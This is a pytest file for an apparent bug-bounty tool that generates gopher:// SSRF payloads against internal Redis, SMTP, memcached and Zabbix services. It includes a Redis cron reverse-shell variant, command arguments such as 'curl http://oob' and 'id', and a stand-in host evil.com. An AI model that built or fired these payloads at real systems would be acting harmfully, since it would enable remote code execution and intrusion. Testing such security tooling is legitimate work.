"""v5.6: native gopher payload generator (Python-3 replacement for Gopherus)."""

import bounty_recon as b


def test_redis_rev_uses_real_newlines_not_literal():
    p = b.make_gopher_payload("redis-rev", rhost="10.0.0.5", rport="9001")
    assert p.startswith("gopher://127.0.0.1:6379/_")
    assert "%0A" in p                 # real newline bytes in the cron value
    assert "%5Cn" not in p            # NOT literal backslash-n (would break cron)
    assert "10.0.0.5" in p and "9001" in p
    assert "config%20set%20dir" in p.lower() or "config set dir" in b.unquote(p)


def test_redis_cmd_variant():
    p = b.make_gopher_payload("redis", cmd="curl http://oob")
    assert "gopher://" in p and "flushall" in b.unquote(p)


def test_smtp_and_memcached_and_zabbix():
    assert b.make_gopher_payload("smtp", rhost="evil.com").startswith("gopher://127.0.0.1:25/_")
    assert b.make_gopher_payload("memcached").startswith("gopher://127.0.0.1:11211/_")
    assert b.make_gopher_payload("zabbix", cmd="id").startswith("gopher://127.0.0.1:10051/_")


def test_custom_host_port():
    p = b.make_gopher_payload("redis", host="10.1.1.1", port=6380)
    assert p.startswith("gopher://10.1.1.1:6380/_")


def test_binary_services_defer_to_ssrfmap():
    for svc in ("fastcgi", "mysql"):
        r = b.make_gopher_payload(svc)
        assert isinstance(r, dict) and "SSRFmap" in r["note"]


def test_unknown_service_errors():
    r = b.make_gopher_payload("bogus")
    assert isinstance(r, dict) and "error" in r
